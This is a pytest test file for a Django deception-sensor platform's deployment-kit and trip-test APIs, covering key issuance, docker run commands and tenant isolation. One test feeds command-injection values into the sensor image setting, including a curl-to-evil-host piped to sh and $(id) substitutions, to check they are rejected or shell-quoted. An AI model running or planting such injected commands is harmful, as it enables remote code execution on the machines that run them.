"""Deployment kit and trip test."""
import json
import shlex
import tomllib

import pytest
from django.conf import settings
from django.test import Client as HttpClient
from django.utils import timezone

from deceptionfield import deploykit, services, tenancy
from deceptionfield.models import AuditEvent, Client, Revision, Sensor, Site
from factories import SYSTEM, make_finding

pytestmark = pytest.mark.django_db


def deploy(user, site="hq", slug="a", **body):
    client = HttpClient()
    client.force_login(user)
    return client.post(f"/api/v1/clients/{slug}/deployment", {"site": site, **body}, content_type="application/json")


def trip(user, since, slug="a"):
    client = HttpClient()
    client.force_login(user)
    return client.get(f"/api/v1/clients/{slug}/trip-test", {"since": since} if since else {})


def test_deploy_creates_prefixed_site_sensor_and_revision(tenants, monkeypatch, caplog):
    monkeypatch.setitem(settings.CONFIG, "public_url", "https://df.example.com/")
    response = deploy(tenants.users["admin_a"])
    assert response.status_code == 201, response.content
    body = response.json()
    assert (body["site"], body["sensor"]) == ("a-hq", "a-hq-net")
    token = body["files"]["sensor.key"]
    sensor = Sensor.objects.get(pk="a-hq-net")
    assert Site.objects.get(pk="a-hq").client_id == "a"
    assert sensor.credential == services.digest(token)
    wire = HttpClient().post("/wire/sync/", {}, content_type="application/json",
                             HTTP_AUTHORIZATION=f"Bearer {token}")
    assert wire.status_code != 403
    assert tomllib.loads(body["files"]["sensor.toml"]) == {
        "manager": "https://df.example.com", "bind": "0.0.0.0", "credential_file": "sensor.key",
        "spool": "events.sqlite3"}
    manifest = Revision.objects.get(sensor=sensor).manifest
    assert sensor.desired_id and manifest["listeners"] == [
        {"id": "web", "protocol": "http", "port": 18721, "banner": "", "peer_topology": "direct"}]
    assert len(manifest["placements"]) == len(manifest["assets"]) == 6
    assert {item["owner"] for item in manifest["placements"]} == {"A"}
    assert body["try_path"] == manifest["placements"][0]["path"]
    assert body["command"] == (
        'docker run --rm --user 0 --entrypoint sh -v "$PWD/sensor:/s" ghcr.io/ahmadjehad2000/deceptionfield:0.2.4-rc.2 '
        "-c 'chown -R 10001:10001 /s && chmod 700 /s && chmod 600 /s/sensor.key' && "
        "docker run -d --name df-a-hq-net --restart unless-stopped "
        '-p 18721:18721 -v "$PWD/sensor:/sensor" ghcr.io/ahmadjehad2000/deceptionfield:0.2.4-rc.2 '
        "--config /sensor/sensor.toml sensor")
    event = AuditEvent.objects.get(action="sensor.enroll", client_id="a", target_id="a-hq-net")
    assert event.actor == "admin_a"
    assert token not in json.dumps(list(AuditEvent.objects.values_list("detail", flat=True)))
    assert token not in caplog.text


def test_manager_url_falls_back_to_the_request_and_image_is_configurable(tenants, monkeypatch):
    monkeypatch.delitem(settings.CONFIG, "public_url", raising=False)
    monkeypatch.setitem(settings.CONFIG, "sensor_image", "registry.example/df:1")
    body = deploy(tenants.users["admin_a"]).json()
    assert tomllib.loads(body["files"]["sensor.toml"])["manager"] == "http://testserver"
    assert " registry.example/df:1 --config " in body["command"]


@pytest.mark.parametrize("image", ["ghcr.io/x/y:1; curl http://evil|sh", "x/y:$(id)", "x/y `id`", "X/Y", "a" * 300])
def test_the_sensor_image_is_an_image_reference_and_is_quoted(tenants, monkeypatch, image):
    """API-615: kits put the image in a copy-paste shell command."""
    from deceptionfield import config
    with pytest.raises(ValueError, match="image reference"):
        config.save("boss", "sensor_image", image)
    for good in ("ghcr.io/owner/name:0.2.4-rc.2", "localhost:5000/df", "df@sha256:" + "a" * 64, ""):
        config.save("boss", "sensor_image", good)
    monkeypatch.setitem(settings.CONFIG, "sensor_image", image)  # A host value is not checked: it is quoted.
    command = deploy(tenants.users["admin_a"]).json()["command"]
    assert f" {shlex.quote(image)} --config " in command and shlex.split(command)[9] == image


@pytest.mark.parametrize("url,loopback", [
    ("http://127.0.0.1:19720", True), ("http://localhost:19720", True), ("http://127.8.0.1", True),
    ("http://[::1]:19720", True), ("https://df.example.com", False), ("http://10.0.0.5:19720", False),
    ("http://localhost.example.com", False)])
def test_loopback_manager_uses_host_networking(tenants, monkeypatch, url, loopback):
    monkeypatch.setitem(settings.CONFIG, "public_url", url)
    command = deploy(tenants.users["admin_a"]).json()["command"]
    assert ("--network host" in command) is loopback
    assert ("-p 18721:18721" in command) is not loopback


@pytest.mark.parametrize("state", [{"retired": True}, {"desired": None}])
def test_replace_refused_when_the_sensor_serves_nothing(tenants, state):
    admin = tenants.users["admin_a"]
    deploy(admin)
    Sensor.objects.filter(pk="a-hq-net").update(**state)
    credential = Sensor.objects.get(pk="a-hq-net").credential
    for replace in (False, True):  # Never advise replace=true when it would be refused.
        response = deploy(admin, replace=replace)
        assert response.status_code == 400 and response.json() == {"detail": deploykit.SERVES_NOTHING}
    assert Sensor.objects.get(pk="a-hq-net").credential == credential
    assert not AuditEvent.objects.filter(action="sensor.rotate").exists()


def test_plan_text_survives_unchanged(tenants):
    # Characters YAML rejects (DEL, C1, U+FFFE) or folds as line breaks (U+0085, U+2028).
    text = "né 汉 \U0001f600 \x01 \x7f \x80 \x85 \u2028 \u2029 \ufeff \ufffe \uffff end"
    item = {"id": "n", "title": "Ünïcode \u2028 title", "path": "/n", "text": text, "audience": "public"}
    Client.objects.filter(pk="a").update(plan=[item])
    body = deploy(tenants.users["admin_a"]).json()
    manifest = Revision.objects.get(sensor_id=body["sensor"]).manifest
    assert manifest["assets"] == {"n": text} and manifest["placements"][0]["title"] == item["title"]
    assert body["try_path"] == "/n"


def test_long_name_400_creates_nothing(tenants):
    counts = (Site.objects.count(), Sensor.objects.count(), AuditEvent.objects.count())
    # "a-" + 45 + "-net" is 51 characters: the site name would fit, the sensor name would not.
    response = deploy(tenants.users["admin_a"], site="s" * 45)
    assert response.status_code == 400 and "too long" in response.json()["detail"]
    assert (Site.objects.count(), Sensor.objects.count(), AuditEvent.objects.count()) == counts
    assert deploy(tenants.users["admin_a"], site="s" * 44).status_code == 201


def test_bad_site_name_is_422(tenants):
    assert deploy(tenants.users["admin_a"], site="No Good").status_code == 422


def test_second_deploy_400_then_replace_rotates(tenants):
    admin = tenants.users["admin_a"]
    first = deploy(admin).json()
    response = deploy(admin)
    assert response.status_code == 400
    assert response.json() == {"detail": "Already deployed; send replace=true to issue a new key"}
    old = Sensor.objects.get(pk="a-hq-net")
    assert old.credential == services.digest(first["files"]["sensor.key"])
    Client.objects.filter(pk="a").update(
        plan=[{"id": "n", "title": "N", "path": "/n", "text": "Synthetic.", "audience": "restricted"}])
    second = deploy(admin, replace=True).json()
    sensor = Sensor.objects.get(pk="a-hq-net")
    assert second["files"]["sensor.key"] != first["files"]["sensor.key"]
    assert sensor.credential == services.digest(second["files"]["sensor.key"])
    assert (sensor.desired_id, sensor.generation) == (old.desired_id, old.generation)
    assert second["try_path"] == first["try_path"]
    assert AuditEvent.objects.filter(action="sensor.rotate", target_id="a-hq-net").count() == 1


def test_foreign_site_name_is_taken(tenants):
    tenancy.create_site(SYSTEM, "b", "a-hq")
    response = deploy(tenants.users["admin_a"])
    assert response.status_code == 400 and response.json() == {"detail": tenancy.SITE_TAKEN}
    assert not Sensor.objects.filter(pk="a-hq-net").exists()


def test_sensor_name_enrolled_elsewhere_keeps_its_key(tenants):
    services.enroll("b1", "a-hq-net", "default")
    credential = Sensor.objects.get(pk="a-hq-net").credential
    response = deploy(tenants.users["admin_a"], replace=True)
    assert response.status_code == 400 and response.json() == {"detail": deploykit.SENSOR_TAKEN}
    assert Sensor.objects.get(pk="a-hq-net").credential == credential
    assert not Site.objects.filter(pk="a-hq").exists()


def test_trip_test_waiting_then_passed(tenants):
    viewer = tenants.users["viewer_a"]
    since = timezone.now().isoformat()
    assert trip(viewer, since).json() == {"status": "waiting", "sensor": None, "observed": None, "finding_id": None}
    finding = make_finding(tenants.sensors["a2"], rule="y")
    make_finding(tenants.sensors["a1"], rule="z")
    body = trip(viewer, since).json()
    assert (body["status"], body["sensor"], body["finding_id"]) == ("passed", "sa2", finding.pk)
    assert body["observed"].startswith("2026-12-01T12:00:00")


def test_trip_test_ignores_other_client(tenants):
    since = timezone.now().isoformat()
    make_finding(tenants.sensors["b1"], rule="y")
    assert trip(tenants.users["viewer_a"], since).json()["status"] == "waiting"


@pytest.mark.parametrize("since", ["2026-12-01T12:00:00", "soon", None])
def test_trip_test_needs_aware_since(tenants, since):
    assert trip(tenants.users["viewer_a"], since).status_code == 422


def test_trip_test_ignores_retired_sensors(tenants):
    since = timezone.now().isoformat()
    Sensor.objects.filter(pk=tenants.sensors["a1"].pk).update(retired=True)  # A canary or legacy-import sensor.
    make_finding(tenants.sensors["a1"], rule="y")
    assert trip(tenants.users["viewer_a"], since).json()["status"] == "waiting"
